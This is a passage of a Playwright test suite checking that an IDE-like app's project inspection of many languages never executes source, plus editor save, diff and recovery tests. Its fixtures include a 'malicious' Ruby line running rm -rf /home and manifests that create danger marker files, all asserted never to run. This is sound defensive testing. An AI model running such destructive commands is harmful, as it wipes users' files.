  const v27MaliciousSource="system('rm', '-rf', '/home')\n";
  writeFileSync(v27Malicious,v27MaliciousSource);
  await page.locator('#dsScriptingInspect').click();
  await page.waitForFunction(()=>
    document.querySelector('#dsScriptingStatus')?.textContent?.includes('inventory complete'));
  const v27Output=await page.locator('#dsScriptingResults').innerText();
  assert.match(v27Output,/lib\/v27_sample\.rb/);
  assert.match(v27Output,/lib\/v27\.lua/);
  assert.match(v27Output,/lib\/V27Sample\.pm/);
  assert.match(v27Output,/V27Sample\.groovy/);
  assert.match(v27Output,/ruby declared packages: rake/);
  assert.match(v27Output,/perl declared packages: Test::More/);
  assert.match(v27Output,/external process/);
  assert.match(v27Output,/no install: true/);
  assert.deepEqual(readFileSync(v27Ruby,'utf8'),v27RubySource,'Ruby discovery must not execute/edit source');
  assert.deepEqual(readFileSync(v27Lua,'utf8'),v27LuaSource,'Lua discovery must not execute/edit source');
  assert.deepEqual(readFileSync(v27Perl,'utf8'),v27PerlSource,'Perl discovery must not execute/edit source');
  assert.deepEqual(readFileSync(v27Groovy,'utf8'),v27GroovySource,'Groovy discovery must not execute/edit source');
  assert.deepEqual(readFileSync(v27Malicious,'utf8'),v27MaliciousSource,
    'Malicious Ruby source remains byte-identical and unexecuted');
  await page.locator('#dsScriptingAgent').click();
  assert.equal(await page.locator('#studioAgentAction').inputValue(),'deployment_readiness');
  assert.match(await page.locator('#studioAgentMessage').inputValue(),/V27 Ruby, Lua, Perl and Groovy readiness/);
  await page.screenshot({path:path.join(output,'developer-studio-v27-scripting.png')});

  // V28: numerical experiment/source/lock/notebook inspection is fully inert.
  const v28Experiments=path.join(devProject,'experiments');
  const v28Data=path.join(devProject,'data');
  const v28Notebook=path.join(devProject,'notebooks');
  for(const folder of [v28Experiments,v28Data,v28Notebook])mkdirSync(folder,{recursive:true});
  const v28CSV=path.join(v28Data,'measurements.csv');
  const v28CSVSource='value\n10\n20\n30\n40\n50\n';
  writeFileSync(v28CSV,v28CSVSource);
  const v28Manifest=path.join(devProject,'experiment.json');
  writeFileSync(v28Manifest,JSON.stringify({
    version:1,name:'V28-Reproducible-Mean',dataset:'data/measurements.csv',
    column:'value',expected:{count:5,sum:150,mean:30},
    scripts:{r:'experiments/compute.R',julia:'experiments/compute.jl',octave:'experiments/compute.m'}
  }));
  const v28Scripts={
    'compute.R':'values <- read.csv("data/measurements.csv")$value\nprint(mean(values))\n',
    'compute.jl':'values = [10,20,30,40,50]\nprintln(sum(values))\n',
    'compute.m':'values = [10,20,30,40,50]; disp(mean(values));\n'
  };
  for(const [name,source] of Object.entries(v28Scripts))
    writeFileSync(path.join(v28Experiments,name),source);
  writeFileSync(path.join(devProject,'renv.lock'),JSON.stringify({R:{Version:'unknown'},Packages:{}}));
  writeFileSync(path.join(devProject,'octave-packages.json'),JSON.stringify({packages:[]}));
  writeFileSync(path.join(v28Notebook,'study.ipynb'),JSON.stringify({
    nbformat:4,nbformat_minor:5,metadata:{kernelspec:{name:'ir'}},
    cells:[{cell_type:'code',source:['system("touch V28_BAD")'],metadata:{},
      outputs:[],execution_count:null}]
  }));
  await page.locator('#dsScienceInspect').click();
  await page.waitForFunction(()=>
    document.querySelector('#dsScienceStatus')?.textContent?.includes('inspection complete'));
  const v28Body=await page.locator('#dsScienceResults').innerText();
  assert.match(v28Body,/V28-Reproducible-Mean/);
  assert.match(v28Body,/count=5 sum=150 mean=30/);
  assert.match(v28Body,/Manifest expected data matches: true/);
  assert.match(v28Body,/experiment\.json/);
  assert.match(v28Body,/experiments\/compute\.R/);
  assert.match(v28Body,/experiments\/compute\.jl/);
  assert.match(v28Body,/experiments\/compute\.m/);
  assert.match(v28Body,/Jupyter notebooks/);
  assert.match(v28Body,/never executed or trusted saved outputs/);
  assert.match(v28Body,/Inspection executed source=false/);
  assert.deepEqual(readFileSync(v28CSV,'utf8'),v28CSVSource,'V28 CSV cannot be modified by inspection');
  for(const [name,source] of Object.entries(v28Scripts))
    assert.deepEqual(readFileSync(path.join(v28Experiments,name),'utf8'),source,
      'V28 R, Julia or Octave code cannot be executed/modified by inspection');
  assert.equal(existsSync(path.join(devProject,'V28_BAD')),false,
    'Notebook code must not run on inspection');
  await page.locator('#dsScienceAgent').click();
  assert.equal(await page.locator('#studioAgentAction').inputValue(),'deployment_readiness');
  assert.match(await page.locator('#studioAgentMessage').inputValue(),/V28 scientific reproducibility/);
  await page.screenshot({path:path.join(output,'developer-studio-v28-science-reproducibility.png')});

  // V29: Scala/F#/Clojure metadata is discovered without evaluating sbt or EDN.
  const v29Scala=path.join(devProject,'test','Fixture.scala');
  const v29Fsharp=path.join(devProject,'test','Fixture.fsx');
  const v29Clojure=path.join(devProject,'test','fixture_test.clj');
  const v29ScalaSource='object Fixture extends App { println("V29_SCALA_PASS 42") }\n';
  const v29FsharpSource='printfn "V29_FSHARP_PASS 42"\n';
  const v29ClojureSource='(println "V29_CLOJURE_PASS 42")\n';
  writeFileSync(v29Scala,v29ScalaSource);
  writeFileSync(v29Fsharp,v29FsharpSource);
  writeFileSync(v29Clojure,v29ClojureSource);
  const v29Sbt=path.join(devProject,'build.sbt');
  const v29Deps=path.join(devProject,'deps.edn');
  writeFileSync(v29Sbt,'name := "V29 example"\n');
  writeFileSync(v29Deps,'{:paths ["test"] :deps {}}\n');
  await page.locator('#dsFunctionalInspect').click();
  await page.waitForFunction(() =>
    document.querySelector('#dsFunctionalStatus')?.textContent?.includes('Inert project inventory ready'));
  const v29Body=await page.locator('#dsFunctionalResults').innerText();
  assert.match(v29Body,/test\/Fixture\.scala/);
  assert.match(v29Body,/test\/Fixture\.fsx/);
  assert.match(v29Body,/test\/fixture_test\.clj/);
  assert.match(v29Body,/build\.sbt/);
  assert.match(v29Body,/deps\.edn/);
  assert.match(v29Body,/Source executed: false/);
  assert.match(v29Body,/dependencies resolved: false/);
  assert.deepEqual(readFileSync(v29Scala,'utf8'),v29ScalaSource);
  assert.deepEqual(readFileSync(v29Fsharp,'utf8'),v29FsharpSource);
  assert.deepEqual(readFileSync(v29Clojure,'utf8'),v29ClojureSource);
  assert.equal(await page.locator('#dsFunctionalRun').isEnabled(),false,
    'V29 must not run an executable unless the project is trusted and tool pinned');
  await page.locator('#dsFunctionalAgent').click();
  assert.equal(await page.locator('#studioAgentAction').inputValue(),'deployment_readiness');
  assert.match(await page.locator('#studioAgentMessage').inputValue(),/V29 Scala, F# and Clojure readiness/);
  await page.screenshot({path:path.join(output,'developer-studio-v29-functional-enterprise.png')});

  // V30: Elixir, Erlang and Gleam manifest/source discovery must be inert.
  const v30Elixir=path.join(devProject,'test','v30_fixture.exs');
  const v30Escript=path.join(devProject,'test','v30_fixture.escript');
  const v30GleamFolder=path.join(devProject,'src');
  mkdirSync(v30GleamFolder,{recursive:true});
  const v30Gleam=path.join(v30GleamFolder,'v30_fixture.gleam');
  const v30ElixirSource='IO.puts("V30_ELIXIR_PASS 42")\n';
  const v30EscriptSource='#!/usr/bin/env escript\nmain(_) -> io:format("V30_ERLANG_PASS 42~n").\n';
  const v30GleamSource='pub fn answer() { 6 * 7 }\n';
  writeFileSync(v30Elixir,v30ElixirSource);
  writeFileSync(v30Escript,v30EscriptSource);
  writeFileSync(v30Gleam,v30GleamSource);
  writeFileSync(path.join(devProject,'mix.exs'),
    'File.write!("V30_DANGER", "must never execute this manifest")\n');
  writeFileSync(path.join(devProject,'rebar.config'),'{deps, []}.\n');
  writeFileSync(path.join(devProject,'gleam.toml'),
    'name = "v30_fixture"\nversion = "1.0.0"\ntarget = "erlang"\n[dependencies]\n');
  await page.locator('#dsBeamInspect').click();
  await page.waitForFunction(()=>
    document.querySelector('#dsBeamStatus')?.textContent?.includes('inventory complete'));
  const v30Text=await page.locator('#dsBeamResults').innerText();
  assert.match(v30Text,/test\/v30_fixture\.exs/);
  assert.match(v30Text,/test\/v30_fixture\.escript/);
  assert.match(v30Text,/src\/v30_fixture\.gleam/);
  assert.match(v30Text,/mix\.exs/);
  assert.match(v30Text,/rebar\.config/);
  assert.match(v30Text,/gleam\.toml/);
  assert.match(v30Text,/Code executed: false/);
  assert.match(v30Text,/Dependencies resolved: false/);
  assert.equal(existsSync(path.join(devProject,'V30_DANGER')),false);
  assert.deepEqual(readFileSync(v30Elixir,'utf8'),v30ElixirSource);
  assert.deepEqual(readFileSync(v30Escript,'utf8'),v30EscriptSource);
  assert.deepEqual(readFileSync(v30Gleam,'utf8'),v30GleamSource);
  assert.equal(await page.locator('#dsBeamRun').isEnabled(),false);
  await page.locator('#dsBeamAgent').click();
  assert.equal(await page.locator('#studioAgentAction').inputValue(),'deployment_readiness');
  assert.match(await page.locator('#studioAgentMessage').inputValue(),
    /V30 Elixir, Erlang and Gleam/);
  await page.screenshot({path:path.join(output,'developer-studio-v30-beam-languages.png')});

  // V31: five-language source inspection must remain inert and review-only.
  const v31Haskell=path.join(devProject,'test','v31_fixture.hs');
  const v31Ocaml=path.join(devProject,'test','v31_fixture.ml');
  const v31Lisp=path.join(devProject,'test','v31_fixture.lisp');
  const v31Scheme=path.join(devProject,'test','v31_fixture.scm');
  const v31Prolog=path.join(devProject,'test','v31_fixture.pl');
  const v31Contents=[
    ['v31_fixture.hs','main :: IO ()\nmain = putStrLn "V31_HASKELL_PASS 42"\n'],
    ['v31_fixture.ml','let () = print_endline "V31_OCAML_PASS 42"\n'],
    ['v31_fixture.lisp','(format t "V31_LISP_PASS 42~%")\n'],
    ['v31_fixture.scm','(display "V31_SCHEME_PASS 42")\n'],
    ['v31_fixture.pl','main :- writeln("V31_PROLOG_PASS 42").\n']
  ];
  for(const [filename,code] of v31Contents)
    writeFileSync(path.join(devProject,'test',filename),code);
  writeFileSync(path.join(devProject,'cabal.project'),'packages: .\n');
  writeFileSync(path.join(devProject,'dune-project'),'(lang dune 3.0)\n');
  writeFileSync(path.join(devProject,'project.asd'),
    '#.(uiop:run-program (list "touch" "V31_DANGER"))\n');
  writeFileSync(path.join(devProject,'pack.pl'),'name(v31_fixture).\n');
  await page.locator('#dsLogicInspect').click();
  await page.waitForFunction(() =>
    document.querySelector('#dsLogicStatus')?.textContent?.includes('Inspection complete'));
  const v31Text=await page.locator('#dsLogicResults').innerText();
  for(const [filename] of v31Contents)
    assert.ok(v31Text.includes(filename),'V31 source visible: '+filename);
  for(const name of ['cabal.project','dune-project','project.asd','pack.pl'])
    assert.ok(v31Text.includes(name),'V31 manifest visible: '+name);
  assert.match(v31Text,/Runtime used: false/);
  assert.match(v31Text,/dependencies resolved: false/);
  assert.equal(existsSync(path.join(devProject,'V31_DANGER')),false);
  for(const [filename,code] of v31Contents)
    assert.equal(readFileSync(path.join(devProject,'test',filename),'utf8'),code);
  assert.equal(await page.locator('#dsLogicRun').isEnabled(),false);
  await page.locator('#dsLogicAgent').click();
  assert.equal(await page.locator('#studioAgentAction').inputValue(),'deployment_readiness');
  assert.match(await page.locator('#studioAgentMessage').inputValue(),
    /V31 Haskell, OCaml, Common Lisp, Scheme and Prolog/);
  await page.screenshot({path:path.join(output,'developer-studio-v31-functional-logic.png')});

  // V32: static Fortran/COBOL/Ada/Pascal/Assembly/Visual Basic discovery.
  const v32Source=[
    ['v32_fixture.f90','program v32_fixture\n print *, "V32_FORTRAN_PASS 42"\nend program\n'],
    ['v32_fixture.cob','       identification division.\n       program-id. v32fixture.\n'],
    ['v32_fixture.adb','procedure V32_Fixture is\nbegin\n null;\nend V32_Fixture;\n'],
    ['v32_fixture.pas','program V32Fixture;\nbegin\nend.\n'],
    ['v32_fixture.asm','bits 64\nsection .text\nglobal v32_answer\n'],
    ['v32_fixture.vb','Module V32Fixture\nEnd Module\n'],
    ['v32_fixture.vbs','WScript.Echo "V32_SAMPLE"\n']
  ];
  for(const [filename,source] of v32Source)
    writeFileSync(path.join(devProject,'test',filename),source);
  writeFileSync(path.join(devProject,'fpm.toml'),'name = "v32_fixture"\n');
  writeFileSync(path.join(devProject,'alire.toml'),'name = "v32_fixture"\n');
  writeFileSync(path.join(devProject,'legacy.gpr'),'project Legacy is end Legacy;\n');
  writeFileSync(path.join(devProject,'legacy.vbproj'),'<Project />\n');
  writeFileSync(path.join(devProject,'Makefile'),
    'all:\n\ttouch V32_DANGER\n');
  await page.locator('#dsLegacyInspect').click();
  await page.waitForFunction(() =>
    document.querySelector('#dsLegacyStatus')?.textContent?.includes('Inspection complete'));
  const v32Text=await page.locator('#dsLegacyResults').innerText();
  for(const [filename,source] of v32Source){
    assert.ok(v32Text.includes(filename),'V32 file in source evidence: '+filename);
    assert.equal(readFileSync(path.join(devProject,'test',filename),'utf8'),source);
  }
  for(const filename of ['fpm.toml','alire.toml','legacy.gpr','legacy.vbproj','Makefile'])
    assert.ok(v32Text.includes(filename),'V32 manifest: '+filename);
  assert.match(v32Text,/Source executed: false/);
  assert.match(v32Text,/dependencies resolved: false/);
  assert.equal(existsSync(path.join(devProject,'V32_DANGER')),false);
  assert.equal(await page.locator('#dsLegacyCompile').isEnabled(),false);
  await page.locator('#dsLegacyAgent').click();
  assert.equal(await page.locator('#studioAgentAction').inputValue(),'deployment_readiness');
  assert.match(await page.locator('#studioAgentMessage').inputValue(),
    /Developer Studio V32 Fortran, COBOL, Ada, Pascal, Assembly/);
  await page.screenshot({path:path.join(output,'developer-studio-v32-legacy-specialist.png')});

  // V33: workbench layout and one-prompt Agent UI are present without execution.
  assert.equal(await page.locator('.ds-v33-title').count(),1);
  assert.equal(await page.locator('#dsV33AgentPanel').count(),1);
  assert.equal(await page.locator('#dsV33Prompt').inputValue(),'');
  assert.equal(await page.locator('#dsV33Stop').isDisabled(),true);
  if(await page.locator('#dsV33ToolsDrawer').isVisible())await page.locator('#dsV33CloseTools').click();
  await page.locator('#dsV33ToolsDrawer').waitFor({state:'hidden'});
  await page.locator('#dsV33Tools').click();
  assert.equal(await page.locator('#dsV33ToolsDrawer').isVisible(),true);
  assert.equal(await page.locator('#dsWasmInspect').count(),1);
  writeFileSync(path.join(devProject,'test','v33_fixture.wat'),
    '(module (func (export "answer") (result i32) i32.const 42))');
  writeFileSync(path.join(devProject,'test','v33_fixture.wasm'),
    Buffer.from([0,97,115,109,1,0,0,0]));
  await page.locator('#dsWasmInspect').click();
  await page.waitForFunction(() =>
    document.querySelector('#dsWasmStatus')?.textContent?.includes('Inspection complete'));
  const wasmText=await page.locator('#dsWasmResults').innerText();
  assert.match(wasmText,/v33_fixture.wat/);
  assert.match(wasmText,/v33_fixture.wasm/);
  assert.match(wasmText,/"runtime_started": false/);
  assert.match(wasmText,/"deployment_started": false/);
  await page.locator('#dsV33CloseTools').click();
  assert.equal(await page.locator('#dsV33ToolsDrawer').isVisible(),false);
  await page.screenshot({path:path.join(output,'developer-studio-v33-workbench.png')});

  // V34: guided onboarding and task shortcuts without triggering an agent run.
  assert.equal(await page.locator('.ds-v34-guide').count(),1);
  assert.equal(await page.locator('#dsV34Project').count(),1);
  assert.equal(await page.locator('#dsV34Trust').count(),1);
  assert.equal(await page.locator('#dsV34Prompt').count(),1);
  await page.locator('.ds-v34-chip').filter({hasText:'Explain project'}).click();
  assert.match(await page.locator('#dsV33Prompt').inputValue(),/Inspect this workspace/);
  assert.equal(await page.locator('#dsV33Stop').isDisabled(),true);
  assert.equal(await page.locator('#dsV33AgentTimeline .ds-v33-user').count(),0);
  await page.screenshot({path:path.join(output,'developer-studio-v34-guided-workbench.png')});

  // Restore the editor to its pre-V11 single-source context before the
  // original V2/V3 save/lifecycle regression assertions run.
  for(const name of ['method.tex','references.bib']){
    const tab=page.locator('.ds-tab').filter({hasText:name});
    if(await tab.count())await tab.locator('.ds-tab-close').click();
  }
  await page.locator('.ds-tab-select',{hasText:'main.ts'}).click();
  await page.locator('#dsModeEdit').click();
  await page.waitForFunction(()=>document.querySelector('#dsSourceText')?.value?.includes('read-only'));

  await replaceDeveloperSource('export const title = "edited";\n');
  assert.equal(await page.locator('#dsSaveFile').isEnabled(),true);
  const navDismissed=dismissMwDialog();
  await page.locator('#newChat').click();
  await navDismissed;
  assert.equal(await page.evaluate(() => location.hash), '#/developer', 'dirty edits must not be discarded on navigation');
  assert.match(await page.locator('#dsSourceText').inputValue(),/edited/);
  await page.locator('#dsModePreview').click();
  const previewState=await page.locator('#dsHighlighted').evaluate(node=>({
    hidden:node.hidden,display:getComputedStyle(node).display,
    rect:node.getBoundingClientRect().toJSON(),
    editorHidden:document.querySelector('#dsSourceText')?.hidden,
    pressed:document.querySelector('#dsModePreview')?.getAttribute('aria-pressed'),
    status:document.querySelector('#dsStatus')?.textContent,
  }));
  assert.equal(await page.locator('#dsHighlighted').isVisible(),true,JSON.stringify(previewState));
  await page.locator('#dsModeEdit').click();
  acceptMwDialog();
  await page.locator('#dsSaveFile').click();
  await page.waitForFunction(() => /Saved:|Save blocked:|Save failed:/.test(document.querySelector('#dsStatus')?.textContent||''));
  assert.match(await page.locator('#dsStatus').innerText(),/Saved:/,'V2 safe save status');
  assert.equal(readFileSync(path.join(devProject,'main.ts'),'utf8'),'export const title = "edited";\n');
  await page.locator('.ds-entry', {hasText:'other.py'}).click();
  await page.waitForFunction(() => document.querySelectorAll('.ds-tab').length===2);
  await page.locator('.ds-tab-select', {hasText:'main.ts'}).click();
  await replaceDeveloperSource('export const title = "unsaved";\n');
  writeFileSync(path.join(devProject,'main.ts'),'export const title = "externally edited";\n');
  acceptMwDialog();
  await page.locator('#dsSaveFile').click();
  await page.waitForFunction(() => document.querySelector('#dsStatus')?.textContent?.includes('Save blocked:'));
  assert.match(readFileSync(path.join(devProject,'main.ts'),'utf8'),/externally edited/);
  assert.match(await page.locator('#dsSourceText').inputValue(),/unsaved/);
  acceptMwDialog();
  await page.locator('#dsReloadFile').click();
  await page.waitForFunction(() => document.querySelector('#dsSourceText')?.value?.includes('externally edited'));
  await page.screenshot({path:path.join(output,'developer-studio-v2-safe-editor.png')});

  // V3: real Monaco split, disk diff, private recovery and reversible file ops.
  await page.locator('#dsSplit').click();
  await page.locator('#dsMonacoSplit .monaco-editor').waitFor({state:'visible'});
  assert.equal(await page.locator('#dsSplit').getAttribute('aria-pressed'),'true');
  await replaceDeveloperSource('export const title = "v3 recovery";\n');
  const savedSource=readFileSync(path.join(devProject,'main.ts'));
  await page.locator('#dsSnapshot').click();
  await page.waitForFunction(() => document.querySelector('#dsStatus')?.textContent?.includes('recovery snapshot recorded'));
  assert.deepEqual(readFileSync(path.join(devProject,'main.ts')),savedSource,'snapshot must never change disk source');
  await page.locator('#dsDiff').click();
  await page.waitForFunction(() =>
    document.querySelector('#dsDiffPreview')?.hidden===false ||
    document.querySelector('#dsStatus')?.textContent?.includes('Cannot generate diff:'));
  const diffDebug=await page.locator('#dsDiffPreview').evaluate(node=>({
    hidden:node.hidden,style:node.style.display,display:getComputedStyle(node).display,
    status:document.querySelector('#dsStatus')?.textContent,
    text:node.textContent?.slice(0,250),mode:document.querySelector('#dsModeEdit')?.getAttribute('aria-pressed')
  }));
  assert.equal(await page.locator('#dsDiffPreview').isVisible(),true,JSON.stringify(diffDebug));
  assert.match(await page.locator('#dsDiffPreview').innerText(),/Saved source/);
  assert.match(await page.locator('#dsDiffPreview').innerText(),/v3 recovery/);
  await page.locator('#dsModeEdit').click();
  await page.locator('#dsRecover').click();
  await confirmFileOperation(/Discard current unsaved changes/);
  await confirmFileOperation(/Load the latest private recovery snapshot/);
  await page.waitForFunction(() => document.querySelector('#dsStatus')?.textContent?.includes('Recovered an unsaved working copy'));
  assert.deepEqual(readFileSync(path.join(devProject,'main.ts')),savedSource);
  await page.locator('#dsReloadFile').click();
  await confirmFileOperation(/Discard unsaved changes to main.ts and reload from disk/);
  await page.waitForFunction(() => document.querySelector('#dsSourceText')?.value?.includes('externally edited') &&
    document.querySelector('#dsEditorState')?.textContent?.startsWith('Saved') &&
    document.querySelector('#dsSaveFile')?.disabled===true);
  await page.locator('#dsCreate').click();
  await submitFilePrompt(/New source file path relative to the project/, 'generated.txt');
  await confirmFileOperation(/Create an empty file at generated.txt/);
  await page.waitForFunction(() => /New source file created:|Create refused:/.test(document.querySelector('#dsStatus')?.textContent||''));
  assert.match(await page.locator('#dsStatus').innerText(),/New source file created: generated.txt/);
  await page.waitForFunction(() => Array.from(document.querySelectorAll('.ds-file-name')).some(n=>n.textContent==='generated.txt'));
  assert.equal(readFileSync(path.join(devProject,'generated.txt')).length,0);
  await page.locator('.ds-entry',{hasText:'generated.txt'}).click();
  await page.waitForFunction(() => document.querySelector('#dsFilename')?.textContent==='generated.txt');
  await page.locator('#dsTrash').click();
  await confirmFileOperation(/Move generated.txt into private local recovery/);
  await page.waitForFunction(() => /Archived generated.txt|Archive refused:/.test(document.querySelector('#dsStatus')?.textContent||''));
  assert.match(await page.locator('#dsStatus').innerText(),/Archived generated.txt/);
  await page.waitForFunction(() => !Array.from(document.querySelectorAll('.ds-file-name')).some(n=>n.textContent==='generated.txt'));
  assert.equal(existsSync(path.join(devProject,'generated.txt')),false);
  await page.locator('#dsRestore').click();
  await submitFilePrompt(/Project-relative path of the archived file to restore/, 'generated.txt');
  await confirmFileOperation(/Restore the latest archive for generated.txt/);
  await page.waitForFunction(() => /Restored generated.txt|Restore refused:/.test(document.querySelector('#dsStatus')?.textContent||''));
  assert.match(await page.locator('#dsStatus').innerText(),/Restored generated.txt/);
  await page.waitForFunction(() => Array.from(document.querySelectorAll('.ds-file-name')).some(n=>n.textContent==='generated.txt'));
  assert.equal(readFileSync(path.join(devProject,'generated.txt')).length,0);
  await page.screenshot({path:path.join(output,'developer-studio-v3-safe-lifecycle.png')});

  // V4: literal search, guarded replacement proposal, keyboard navigation.
  assert.equal(await page.locator('#dsRootStrip .ds-root-chip').count()>=1,true,
    'Multi-root navigator must show approved locations');
  await page.locator('#dsSearchQuery').fill('externally');
  await page.locator('#dsSearchGo').click();
  await page.locator('#dsSearchResults .ds-search-hit').first().waitFor();
  assert.match(await page.locator('#dsResultSummary').innerText(),/matches/);
  assert.equal(await page.locator('#dsSearchResults .ds-search-hit').count()>=1,true);
  await page.locator('#dsSearchResults .ds-search-hit').first().click();
  await page.waitForFunction(() => document.querySelector('#dsFilename')?.textContent==='main.ts');
  const v4Before=readFileSync(path.join(devProject,'main.ts'));
  await page.locator('#dsReplaceValue').fill('reviewed');
  await page.locator('#dsReplaceReview').click();
  await page.locator('#dsReplacePreview').waitFor({state:'visible'});
  assert.match(await page.locator('#dsReplacePreview').innerText(),/reviewed/);
  assert.deepEqual(readFileSync(path.join(devProject,'main.ts')),v4Before,
    'Search-and-replace preview must never write source');
  acceptMwDialog();
  await page.locator('#dsReplaceApply').click();
  await page.waitForFunction(() => document.querySelector('#dsSourceText')?.value?.includes('reviewed'));
  assert.deepEqual(readFileSync(path.join(devProject,'main.ts')),v4Before,
    'Loading a proposed replacement must create unsaved text only');
  acceptMwDialog();
  await page.locator('#dsSaveFile').click();
  await page.waitForFunction(() => document.querySelector('#dsStatus')?.textContent?.includes('Saved:'));
  assert.match(readFileSync(path.join(devProject,'main.ts'),'utf8'),/reviewed/);

  await page.keyboard.press('ControlOrMeta+Shift+P');
  assert.equal(await page.locator('#dsCommandPalette').evaluate(node=>node.open),true);
  await page.locator('#dsPaletteFilter').fill('Focus source search');
  await page.keyboard.press('Enter');
  assert.equal(await page.locator('#dsCommandPalette').evaluate(node=>node.open),false);
  assert.equal(await page.evaluate(() => document.activeElement?.id),'dsSearchQuery');
  await page.locator('#dsPanelHandle').focus();
  await page.keyboard.press('ArrowRight');
  assert.equal(await page.locator('#dsPanelHandle').getAttribute('aria-valuenow'),'37');

  acceptMwDialog();
  // The checkbox unchecks itself while the async confirm is open, so
  // Playwright's check() (immediate state assertion) cannot be used.
  await page.locator('#dsRemember').click();
  await page.waitForFunction(() => document.querySelector('#dsRemember')?.checked === true);
  const navSaved=await page.evaluate(()=>
    JSON.parse(localStorage.getItem('mewlith.developer.navigation.v4')||'null'));
  assert.equal(navSaved?.project,devProject);
  assert.equal(navSaved?.files?.includes('main.ts'),true);
  assert.equal(JSON.stringify(navSaved).includes('reviewed'),false,
    'Navigation persistence must not contain source text');

  const initialViewport=page.viewportSize();
  await page.setViewportSize({width:390,height:844});
  await page.locator('#dsShowEditor').click();
  assert.equal(await page.locator('section[aria-label="Project files"]').isVisible(),false);
  assert.equal(await page.locator('section[aria-label="Source editor"]').isVisible(),true);
  await page.locator('#dsShowExplorer').click();
  assert.equal(await page.locator('section[aria-label="Project files"]').isVisible(),true);
  assert.equal(await page.locator('section[aria-label="Source editor"]').isVisible(),false);
  if(initialViewport)await page.setViewportSize(initialViewport);
  await page.screenshot({path:path.join(output,'developer-studio-v4-project-navigation.png')});

  // Reload the app to prove opt-in session recovery revalidates the project and
  // reloads sources from disk instead of caching source bytes in localStorage.
  await page.reload();
  await page.locator('#dsRestoreSession').waitFor();
  assert.equal(await page.locator('#dsRemember').isChecked(),true);
  acceptMwDialog();
  await page.locator('#dsRestoreSession').click();
  await page.waitForFunction(() =>
    document.querySelector('#dsStatus')?.textContent?.includes('Session navigation restored'));
  assert.match(await page.locator('#dsSourceText').inputValue(),/reviewed/);
  assert.equal(await page.locator('#dsSaveFile').isDisabled(),true,
    'Resuming navigation must not create or save unsaved source');
  assert.equal(await page.locator('#dsRootStrip .ds-root-chip').count()>=2,true,
    'Multi-root navigator must retain the workspace and selected project');
  await page.locator('#dsSearchQuery').fill('reviewed');
  await page.locator('#dsSearchAcross').selectOption('all');
  await page.locator('#dsSearchGo').click();
  await page.waitForFunction(()=>
    document.querySelectorAll('#dsSearchResults .ds-search-hit').length>=2);
  assert.equal(await page.locator('#dsSearchResults .ds-search-hit').count()>=2,true,
    'Explicit all-roots search must include matching files from approved roots');
  await page.locator('#dsClearSession').click();
  assert.equal(await page.evaluate(()=>
    localStorage.getItem('mewlith.developer.navigation.v4')),null);
  await page.locator('#newChat').click();
  await page.locator('.hero h2').waitFor();
  await page.locator('#quickTheme').click();
  assert.equal(await page.locator('html').getAttribute('data-theme'), 'cloud');
  await page.screenshot({ path: path.join(output, 'workspace-light.png') });
  // Every platform gets the same layout: a plain browser shows the in-page bar with menus, no window controls.
  assert.equal(await page.locator('html').getAttribute('data-chrome'), 'bar');
  if ((page.viewportSize()?.width || 0) > 640) {
    assert.equal(await page.locator('#amMenubar').isVisible(), true, 'browser must show File/Edit/View/Help');
    assert.equal(await page.locator('#amChrome .am-controls').isVisible(), false, 'browser must not draw window controls');
    assert.equal(await page.locator('#amChrome .am-logo').isVisible(), false);
    const barTop = await page.evaluate(() => document.querySelector('#app').getBoundingClientRect().top);
    assert.ok(barTop >= 39, 'workspace must start below the in-page bar');
    await page.locator('#amMenubar [data-menu="view"]').click();
    await page.getByRole('menuitem', { name: /Toggle preview panel/ }).waitFor();
    await page.keyboard.press('Escape');
  }
  await page.evaluate(() => { document.documentElement.dataset.chrome = 'custom'; window.__mewlithChromeBoot(); });
  await page.locator('#amChrome').waitFor();
  assert.equal(await page.getByRole('button', { name: 'Minimize' }).isVisible(), true);
  assert.equal(await page.getByRole('button', { name: 'Maximize' }).isVisible(), true);
  assert.equal(await page.getByRole('button', { name: 'Close' }).isVisible(), true);
  await page.getByRole('button', { name: 'Menu', exact: true }).click();
  await page.getByRole('menuitem', { name: /Quit/ }).waitFor();
  await page.keyboard.press('ArrowDown');
  assert.equal(await page.evaluate(() => document.activeElement?.dataset?.action), 'reload');
  await page.keyboard.press('Escape');
  assert.equal(await page.evaluate(() => document.activeElement?.getAttribute('data-chrome')), 'menu');
  assert.equal(await page.locator('#amAppMenu').isVisible(), false);
  await page.screenshot({ path: path.join(output, 'chrome-home-light.png') });
  await page.locator('#quickTheme').click();
  await page.locator('#quickTheme').click();
  assert.equal(await page.locator('html').getAttribute('data-theme'), 'midnight');
  await page.screenshot({ path: path.join(output, 'chrome-home-dark.png') });
  assert.equal(await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth), true, 'custom chrome must not overflow');
  await page.evaluate(() => { document.documentElement.dataset.chrome = 'bar'; });
  for (const width of [390, 320]) {
    await page.setViewportSize({ width, height: 844 });
    assert.equal(await page.locator('#amChrome').isVisible(), false, 'phones keep the mobile layout without the top bar');
    await page.reload();
    await page.locator('.hero h2').waitFor();
    assert.match(await page.locator('.hero p').innerText(), /don't pick the tools/);
    assert.equal(await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth), true, `no horizontal overflow at ${width}px`);
    assert.equal(await page.locator('#msgs').evaluate(el => el.scrollTop), 0);
    await page.screenshot({ path: path.join(output, `workspace-${width}.png`) });
  }
  // Every existing Studio must have one authenticated central Agent link.
  await page.setViewportSize({width:1280,height:900});
  const studioBridgeChecks = [
    ['documents', 'Document Assistant', 'visible'],
    ['research', 'Research Studio', 'visible'],
    ['spreadsheets', 'Invoice & Spreadsheet Intelligence', 'visible'],
    // Visual Studio (Layout 10) and Developer Studio (chat-first dsx-page) keep
    // the bridge mounted and connected in the DOM while CSS hides the generic panel.
    ['visual', 'Visual Studio', 'attached'],
    ['developer', 'Developer Studio', 'attached'],
  ];
  for (const [name, expectedTitle, bridgeState] of studioBridgeChecks) {
    await page.locator('.nav [data-page="' + name + '"]').click();
    if (name === 'documents') {
      // The simple Files screen intentionally keeps ordinary document editing
      // separate from the advanced review-only central-agent hand-off.
      await page.locator('#dsHello').waitFor();
      await page.getByRole('link', { name: 'Advanced editor' }).click();
    }
    await page.waitForFunction(
      (t) => document.querySelector('#pageTitle')?.textContent === t,
      expectedTitle
    );
    await page.locator('.studio-agent-bridge').waitFor({ state: bridgeState });
    await page.waitForFunction(() => document.querySelector('.studio-agent-state')?.textContent
      === 'Connected to central agent');
    assert.equal(await page.locator('.studio-agent-bridge').count(), 1,
      'Every Studio must share one central Agent bridge: ' + name);
  }
  await page.screenshot({path:path.join(output,'all-five-studios-central-agent.png')});

